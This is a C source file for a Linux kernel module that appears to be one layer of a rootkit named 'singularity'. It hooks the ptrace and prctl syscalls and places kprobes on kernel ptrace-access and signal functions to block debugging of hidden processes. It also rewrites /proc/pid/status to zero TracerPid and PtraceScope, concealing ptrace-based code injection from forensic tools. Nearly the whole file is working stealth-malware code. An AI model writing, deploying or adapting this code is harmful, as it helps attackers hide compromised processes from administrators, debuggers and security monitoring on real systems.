// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 5: Ptrace Injection Artifact Hiding
 * 
 * CRITICAL LAYER - Ptrace-based injection leaves artifacts in /proc/pid/status
 * and other places. Complete hiding of all ptrace artifacts required.
 */

#include <linux/kernel.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/version.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4, 15, 0)
#include <linux/prctl.h>
#else
#include <uapi/linux/prctl.h>
#endif
#include <linux/ptrace.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

// ============================================================================
// Ptrace Artifact Patterns
// ============================================================================

// ============================================================================
// Ptrace Syscall Hooks
// ============================================================================

static sg_syscall_fn_t orig_ptrace;

static asmlinkage long hooked_ptrace(const struct pt_regs *regs)
{
	long request = PT_REGS_ARG0(regs);
	pid_t pid = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(pid) &&
	    (request == PTRACE_ATTACH || request == PTRACE_SEIZE ||
	     request == PTRACE_TRACEME || request == PTRACE_SYSCALL ||
	     request == PTRACE_PEEKTEXT || request == PTRACE_PEEKDATA ||
	     request == PTRACE_POKETEXT || request == PTRACE_POKEDATA)) {
		sg_forensic_log(current->pid, "ptrace", "blocked_request", (int)request);
		return -EPERM;
	}

	return orig_ptrace ? orig_ptrace(regs) : -ENOSYS;
}

// ============================================================================
// Prctl Hooks for Ptrace Control
// ============================================================================

static sg_syscall_fn_t orig_prctl;

static asmlinkage long hooked_prctl(const struct pt_regs *regs)
{
	int option = PT_REGS_ARG0(regs);
	unsigned long arg2 = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid)) {
		if (option == PR_SET_PTRACER) {
			sg_forensic_log(current->pid, "prctl", "set_ptracer_blocked", (int)arg2);
			return 0;
		}
		if (option == PR_GET_DUMPABLE) {
			sg_forensic_log(current->pid, "prctl", "get_dumpable_spoofed", 0);
			return 1;
		}
		if (option == PR_SET_DUMPABLE) {
			sg_forensic_log(current->pid, "prctl", "set_dumpable_blocked", (int)arg2);
			return 0;
		}
	}

	return orig_prctl ? orig_prctl(regs) : -ENOSYS;
}

// ============================================================================
// Ptrace Access Checks
// ============================================================================

static int ptrace_access_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *target = (struct task_struct *)PT_REGS_ARG0(regs);
	unsigned int mode = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(target->pid) && (mode & PTRACE_MODE_READ)) {
		sg_forensic_log(current->pid, "ptrace_access", "read_blocked", target->pid);
		return 1;
	}
	return 0;
}

static int ptrace_may_access_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *target = (struct task_struct *)PT_REGS_ARG0(regs);
	unsigned int mode = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(target->pid) && (mode & PTRACE_MODE_READ)) {
		sg_forensic_log(current->pid, "ptrace_may_access", "blocked", target->pid);
		return 1;
	}
	return 0;
}

static int ptrace_attach_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "ptrace_attach", "probed", 0);
	}
	return 0;
}

static int ptrace_detach_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "ptrace_detach", "probed", 0);
	}
	return 0;
}

// ============================================================================
// Signal Handling (Ptrace uses SIGSTOP/SIGTRAP)
// ============================================================================

static int signal_ptrace_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	int sig = (int)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && (sig == SIGSTOP || sig == SIGTRAP)) {
		sg_forensic_log(current->pid, "signal", "ptrace_signal_blocked", sig);
		return 1;
	}
	return 0;
}

// ============================================================================
// Kprobe Definitions
// ============================================================================

/*
 * /proc/<pid>/status single_open filter: mask TracerPid (and PtraceScope).
 * Registered with SG_SINGLE_STATUS; runs after proc_pid_status emits output.
 */
static void sg_status_ptrace_filter(struct seq_file *m)
{
	char *tp;

	if (!m->buf || !m->count)
		return;

	tp = strnstr(m->buf, "TracerPid:\t", m->count);
	if (tp) {
		char *val = tp + strlen("TracerPid:\t");
		char *end = val;

		if (end < m->buf + m->count && *end != '0') {
			*end = '0';
			while (++end < m->buf + m->count &&
			       *end >= '0' && *end <= '9')
				*end = ' ';
			sg_forensic_log(current->pid, "proc_status",
					"masked_tracer_pid", 0);
		}
	}

	tp = strnstr(m->buf, "PtraceScope:\t", m->count);
	if (tp && tp + strlen("PtraceScope:\t") < m->buf + m->count) {
		tp[strlen("PtraceScope:\t")] = '0';
		sg_forensic_log(current->pid, "proc_status",
				"masked_ptrace_scope", 0);
	}
}

static struct kprobe ptrace_kp = {
	.symbol_name = "ptrace",
	.pre_handler = NULL, // Use syscall hook instead
};

static struct kprobe ptrace_access_kp = {
	.symbol_name = "ptrace_access_vm",
	.pre_handler = ptrace_access_pre_handler,
};

static struct kprobe ptrace_may_access_kp = {
	.symbol_name = "ptrace_may_access",
	.pre_handler = ptrace_may_access_pre_handler,
};

static struct kprobe ptrace_attach_kp = {
	.symbol_name = "ptrace_attach",
	.pre_handler = ptrace_attach_pre_handler,
};

static struct kprobe ptrace_detach_kp = {
	.symbol_name = "ptrace_detach",
	.pre_handler = ptrace_detach_pre_handler,
};

static struct kprobe signal_kp = {
	.symbol_name = "send_signal",
	.pre_handler = signal_ptrace_pre_handler,
};

// ============================================================================
// Initialization
// ============================================================================

int l5_ptrace_init(void)
{
	sg_proc_single_register_layer(SG_SINGLE_STATUS, HK_FLAG_STATUS,
				      "status_ptrace", 5,
				      sg_status_ptrace_filter);

	if (g_syms.sys_call_table) {
#ifdef __NR_ptrace
		sg_install_hook("l5_ptrace", SG_HOOK_SYSCALL,
				(void *)(long)__NR_ptrace, hooked_ptrace,
				(void **)&orig_ptrace);
#endif
#ifdef __NR_prctl
		sg_install_hook("l5_prctl", SG_HOOK_SYSCALL,
				(void *)(long)__NR_prctl, hooked_prctl,
				(void **)&orig_prctl);
#endif
	}

	sg_install_hook("l5_ptrace_access", SG_HOOK_KPROBE,
			"ptrace_access_vm", ptrace_access_pre_handler, NULL);
	sg_install_hook("l5_ptrace_may_access", SG_HOOK_KPROBE,
			"ptrace_may_access", ptrace_may_access_pre_handler, NULL);
	sg_install_hook("l5_ptrace_attach", SG_HOOK_KPROBE,
			"ptrace_attach", ptrace_attach_pre_handler, NULL);
	sg_install_hook("l5_ptrace_detach", SG_HOOK_KPROBE,
			"ptrace_detach", ptrace_detach_pre_handler, NULL);
	sg_install_hook("l5_signal_ptrace", SG_HOOK_KPROBE,
			"send_signal", signal_ptrace_pre_handler, NULL);

	return 0;
}

void l5_ptrace_exit(void)
{
	sg_uninstall_hook("l5_signal_ptrace");
	sg_uninstall_hook("l5_ptrace_detach");
	sg_uninstall_hook("l5_ptrace_attach");
	sg_uninstall_hook("l5_ptrace_may_access");
	sg_uninstall_hook("l5_ptrace_access");
	sg_uninstall_hook("l5_prctl");
	sg_uninstall_hook("l5_ptrace");
	sg_proc_single_unregister(SG_SINGLE_STATUS, sg_status_ptrace_filter);
}